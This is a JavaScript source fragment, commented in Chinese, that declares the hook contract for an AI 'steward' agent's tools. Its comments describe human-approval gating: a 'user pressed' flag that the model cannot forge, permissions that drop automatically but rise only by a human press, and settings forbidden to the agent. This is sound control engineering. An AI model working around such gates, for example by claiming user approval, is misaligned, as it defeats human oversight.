  if (String(head.launchedBy || '') === 'steward') return 'steward';
  return 'user';
}

// 「这条线程要不要进任务索引」。四条【并集】(§4.1):在途 ∪ 今天有动静 ∪ 最近 N 条 ∪ watched。
// 纯函数:在途与最近 N 条这两条靠调用方喂事实(活回合表与目录时序都在 06i 看不见的层),
// 本函数只负责把四条合成一条,不另立第二套判据。
//   input = { now, watched, inFlight, recent }
//     · watched  —— stewardWatchedThread 的结果(调用方已经算过一次,不在这里重算);
//     · inFlight —— 此刻有活回合 或 有未决(= 五态非 done/stopped 的那一半机器事实);
//     · recent   —— 这条线程在「最近 N 条」窗口内(N = config.threadIndexRecent)。
// 参数名用 head/input(与本文件既有两个纯函数同名):32 号文 §4 纪律 12 —— 裸参数名会被依赖图
// 当跨模块符号,起个没在更早模块出现过的名字比省几个字符重要。
function threadVisible(head, input) {
  if (!head || typeof head !== 'object') return false;
  if (head.kind === 'steward' || String(head.id || '') === STEWARD_SESSION_ID) return false;   // 走查 U3:管家自己的会话不是线程,「今天有动静」也不进左栏
  const src = (input && typeof input === 'object') ? input : {};
  if (src.watched === true) return true;
  if (src.inFlight === true) return true;
  if (src.recent === true) return true;
  const stamp = Date.parse(String(head.updatedAt || ''));
  const now = Number.isFinite(Number(src.now)) ? Number(src.now) : Date.now();
  return Number.isFinite(stamp) && (now - stamp) <= THREAD_VISIBLE_TODAY_MS;
}

// ─────────────────────────────────────────────────────────────────────────────
// 延迟绑定命名空间(先例:06c-agent-loop-hooks.js 的 AgentLoopHooks)。本切片(116a)只声明空对象与
// 契约注释,不实现——填充者是后续切片的 13g-steward.js(transport 层,加载时 Object.assign(StewardHooks,
// {...})),消费者是 12-tool-dispatch.js 里 session.kind==='steward' 才 offer 的管家工具 handler。
// 这样 06i(engine,拼接顺序更早)与 13g(transport,拼接顺序更晚)之间不产生编译期循环引用——06i 从不
// import/require 13g,13g 单向往 06i 已声明的对象上挂方法。
//
// 预留键名契约(116c 起 = 17 个管家工具的实现键 + 116b 的三个基础设施键;13g 加载时必须填满,
// 由 steward-tools.static.e2e.js 机械对账「13g 填充键集 ⊇ 本清单」):
//   基础设施(116b): handleApiRoutes(req,res,pathname)、stopInbox({closing})(closing = 程序要关了,不是用户按的停:等着的事不放弃)、inboxState(config)、
//           inboxRead(opts) —— 【原始读取器】,签名与门控都与工具层不同,116b 契约原样保留
//   观察族(tier read): selfStatus(args,ctx)、threadsSearch(args,ctx)、threadStatus(args,ctx)、
//           threadRead(args,ctx)、runsStatus(args,ctx)、inboxReadTool(args,ctx)(它是 steward_inbox_read
//           的门控壳,内部委托上面那个原始 inboxRead)、usage(args,ctx)、health(args,ctx)、auditTail(args,ctx)、
//           missions(args,ctx)(116g:事项级只读视图 —— 聚合态、验收进度、用量、子线程清单)
//   线程族(tier edit): threadNew(args,ctx)、threadContinue(args,ctx)、threadRename(args,ctx)、
//           threadPrioritize(args,ctx)(116h:把一条排队中的线程提到队首,下一个并发位归它)、
//           threadPermission(args,ctx)(116-2a:线程权限【只降不升】,放宽一律 steward.widen_forbidden)、
//           threadNote(args,ctx)(116-2b:给【已在跑】的线程以插话补一句上下文,走 /api/steer 同一通道)
//   决策族(tier exec): decide(args,ctx)、runAction(args,ctx)、
//           threadStop(args,ctx)(117m-A4:线程级停止 —— runAction 只对【班组】有效,普通线程回合
//           没有 runId;收紧类,任何权限档都放行,没在跑回 not_running。实现住 13h,理由同 threadPrioritize)
//   设置族(tier exec,116-2e): configGet(args,ctx)、configSet(args,ctx)
//           —— 按 stewardConfigTierFor 三级分档:free 直写、confirm 须 ctx.userPressed === true、
//           forbidden 整份拒绝(零写入)。落盘走与 POST /api/config 同一个核心。
//   内容族(116-2e): playbookDraft(args,ctx)(tier edit,只起草不保存,每回合 1 次)、
//           skillToggle(args,ctx)(tier exec,与 POST /api/session/skills 共用 setSessionSkillsCore,须确认)、
//           quickAsk(args,ctx)(tier exec,开一条 kind:'quick_ask' 速查线程,每回合 2 次)、
//           enrichInboxRows(rows)(基础设施:13i 每轮落盘前调,给速查会话的 done 行补 quick/answer)
//   线程文件夹: worksStayedIn(from,to)(13j 挂,13d 改会话头时调:旧文件夹有 HyperLink 作品就回它的路径,没有回空串)
//   记忆族(tier edit): memoryWrite(args,ctx)、memoryVeto(args,ctx)、memorySearch(args,ctx)
//   定时任务族(123-M2,37 号文 §3.5;归「如意设置」族,list 是 tier read、其余五个 edit):
//           scheduleCreate(args,ctx)、scheduleList(args,ctx)、schedulePause(args,ctx)、
//           scheduleResume(args,ctx)、scheduleRunNow(args,ctx)、scheduleDelete(args,ctx)
//           —— 实现住 13t-steward-schedule.js(它排在 13s 之后才够得着调度器原语),门控壳仍是
//           13g 的 stewardToolHandler;无人值守(stewardUnattendedByModel)时 create/delete 只提议。
// 全部工具实现键的签名统一为 (args, ctx) 并返回稳定信封(见 13g 的 stewardToolHandler)。
//
// ── ctx.userPressed 的规矩(116-2e,静态锁 steward-tools.static ⑦ 机械看住)──────────────
// `ctx.userPressed === true` 的唯一来源是 13h 的 `POST /api/steward/act` 执行路径 —— 用户在界面上
// 【亲手按下】了那个按钮,13h 在构造 ctx 时置 true。模型回合里的工具调用 ctx 【永远】没有它,
// 13g 的 stewardToolHandler 在进实现前把 args 里任何同名字段剥掉(模型自称「用户按了」不算数)。
// 读它的地方只有五处:
//   ① steward_config_set 的「须确认」判定(13l);
//   ② steward_skill_toggle、steward_thread_new、steward_quick_ask 启用技能共用的「须确认」判定(13l);
//   ③ 117z-E2(§11.21.3):steward_thread_permission 的 `capabilities.desktop === true` ——
//      给一条线程【开】桌面权限是这个工具上唯一的放宽方向,它恒 propose_required(含 auto 档),
//      只有用户亲手按下那枚按钮的那一次能穿过去。收紧方向(desktop:false)与档位轴的收紧一样
//      不读它。这一处【不是】把按钮变成扩权能力的口子:它开的是【会话级】覆盖,全局
//      allowDesktopTools 仍在下面的 forbidden 清册里,管家一个字都改不了。
//   ④ steward_run_action 通过目标线程权限检查后，区分用户手动重跑与管家自动重试。
//      自动重试只处理仍然失败的节点，受重试预算约束。按钮不能用来切换服务商、模型或引擎。
//   ⑤ 13o1(170-6)两处:stewardHoldStops —— 用户说过「先别动这条线程」,他自己按下的这一步不受它拦,后面各道闸一处不少;
//      stewardAgreementEnd —— 他定下的要求和「先别动」,按下按钮才收(字由程序起,原话摆在按钮上面)。
// `stewardMayAct`、永久豁免清单、线程【档位】判定一概【不读】它 ——
// 用户按下一个按钮 ≠ 管家从此获得放宽权限的能力(§3.3 永久豁免第 2 条)。
// 【只降不升的机械规则在新那条轴上原样成立】:能自动的只有降,升永远要人按。
//   回合运行器(116f,由 13h-steward-runner.js 填充;消费者是 06/09/10 的提示词与预算分叉、13g 的
//   轮询器出口与 state 路由 —— 它们全都只看 StewardHooks,不认识 13h,故 13h 无任何入边):
//           buildSystemPrompt(session,config,ctx) -> {stable, volatile}(管家会话整段换掉普通提示词包)
//           contextBudget(session,config,window) -> number(§11.2 预算 = min(配置, 模型窗口) 的触发线)
//           visitNotesPrompt(config) -> string(到访内 L2 压缩用的摘要 prompt)
//           shortenNotices(history, end) -> number(170-8:旧工具结果蒸发时,end 以前的旧事件通知一起缩短成标题;回缩短了几条)
//           onInboxBatch(rows)(116b 每轮写完箱子后调,13h 去抖后起一个收件箱回合)
//           onThreadSettled()(线程结果落定后补拍轮询；13i 注册)
//           recoverWatchedThreads(config,{rowsOnly}) -> Promise<boolean>(启动时从线程持久委托重建未完成任务的处置机会;170-3:连同箱子里收到了、
//             没处理的那几条。false = 箱子这一刻读不成,13i 下一次看成了再叫一次,只补箱子)
//           runnerState(config) -> object(并进 GET /api/steward/state 的响应)
//           handleRunnerApiRoutes(req,res,pathname)(/api/steward/{visit,message,act})
//           stopRunner({closing})/resumeRunner()(一键停机同时停回合队列;start 恢复)
//   116h 线程间仲裁(由 13h-steward-runner.js 填充;消费者是 10 的回合入口、13 的 /api/stop、
//   13d 的事项聚合行与 13g 的 thread_status/路由 —— 同样只看 StewardHooks,不认识 13h):
//           acquireTurnSlot({sessionId,title,cwd,config,signal,onEvent}) -> {granted, release}
//             (回合开始处申请;开关关或管家会话根本不调它)
//           arbiterWait(sessionId) -> {lock?}|{budget?}|{slot?}|null(喂给 06i 的 waitReasonFor,同步只读)
//           arbiterSince(sessionId) -> number(4.0: since when it stands in the queue, 0 = it does not; read by 13e for the list)
//           cancelQueuedTurn(sessionId) -> boolean(/api/stop 把【还在排队】的回合也停掉)
//           arbiterRefresh() -> boolean(POST /api/config 落盘后唤醒队列,让改上限即时生效;170-4:管家两次尝试之间的等待也到此为止)
//           appendUserStop(sessionId,{stopped,queuedStopped}) -> Promise<boolean>
//             (121-K5,34 号文 §4.4 末条 / 33 号文 §0:用户在界面上手按的停止也记一行决策日志。
//              消费者是 13 的 POST /api/stop —— 它拼在 13h 之前,直接调 13j 的 stewardAppendDecision
//              是前向边,所以与 cancelQueuedTurn 同款走这个命名空间。开关关时实现直接返回 false。)
//           (插队与仲裁器快照【不】进命名空间:它们的消费者全在 13h 内部 —— 两条
//            /api/steward/arbiter* 路由、steward_thread_prioritize 实现、并进 state 的 runnerState)
//   线程的记忆(4.0,由 13k1-thread-memory.js 填充):
//           threadMemories(args,ctx)(tier read,工具 steward_thread_memories)、threadMemorySet(args,ctx)(tier edit,工具 steward_thread_memory_set)
//   说好的事(170-6,由 13o1-steward-agreements.js 填充):
//           agreement(args,ctx)(tier edit,工具 steward_agreement:记一条 / 收掉一条)
//           agreementsBlock(config, rows) -> string(13o 每次请求都带;rows = 线程总览行)
//           agreementActs(acts) -> acts(13q 出按钮前:改他定下的事的那几枚,字、原话由程序写;已经收掉的不画;动一条先别动的线程的,写明只做这一步)
//           agreementsHeard(ctx, config) -> 回执行(13q 回合之后:他整条消息就是一句放开,管家没收的由程序收)
//           rightStops(tool,args,ctx,config) -> null | a refusal (13g; 4.0: the level of his rights; 13l asks it for steward_decide)
//           holdStops(tool,args,ctx,config) -> null | 拒绝信封(13g 每个工具都过;13t 选线程时也问)
//           holdReason(sessionId) -> string(13p 自理前问;空串 = 可以动)、holdNeed(那一句) -> agreed_hold | agreed_unread(清单读不出来)、holdOf(sessionId) -> 那一条 | null(13p 恢复时问;读不出来会抛)
//           agreementsDue()(13i 每拍之后:有没有哪一条到日子了,收掉的「先别动」有没有还没回去看的)、agreementsTold(events)(13m:这一批处理完了)
//           handleAgreementRoutes(req,res,pathname)(/api/steward/agreements{,/remove})
//   117l D2 递话通道(由 13h-steward-runner.js 填充;消费者是 13g 的 steward_thread_continue ——
//   同样只看 StewardHooks,不认识 13h):
//           applyThreadTier(session,tier,config) -> {tier, engine:{providerId,model}}
//             (117l D7:把 06i 判出来的那一档落成 session.engineRoute;端点已删时回落全局并记一条审计。
//              住 13h 是因为它要 02 的 normalizeSessionEngineRoute 与 04 的 logEvent —— 06i 够不着)
//           relayDeliver({sessionId,message,title,source,launch}) -> 稳定信封 { ok, channel, … }
//             (按目标状态选通道,顺序 答>批>插>新:answer 走 decideIntervention、
//              permission 不代答、steer 走 steerSessionCore、turn 走调用方给的 launch。
//           relayChannel(sessionId) -> { channel, wait?, questionId?, onCard?, pendingId? }(同步只读,零文件读;onCard = 只能在卡片上答)
//             (117s-G:通道判定本身也上命名空间 —— 13d 的 GET /api/sessions/:id 要把 channel 投影成
//              信封上的 relay 键,经典壳据此决定「发送 / 插话 / 先别发」。递话判据全仓仍只有这一份)
//           currentTurnTrigger() -> 'user' | 'inbox' | ''(同步只读,零文件读)
//           currentTurnSpoken() -> 这一回合是不是用户开口说的
//             (129g:此刻正在跑的那个管家回合是谁触发的。消费者是 13g 的 stewardToolHandler ——
//              09-workflow 造的工具循环 ctx 里【没有】trigger,不补的话所有按 trigger 分档的闸
//              在「模型直接调工具」这条调用面上整个失灵。13g -> 13h 是前向边,故走这里)
//           currentTurnContext() -> { trigger, dispatch? } | null (同步只读)
// Library owner adapters filled by 13k: normalizePlaybook(raw) -> template|null;
// loadAllPlaybooks() -> Promise<template[]>; no parallel template repository.
const StewardHooks = {};
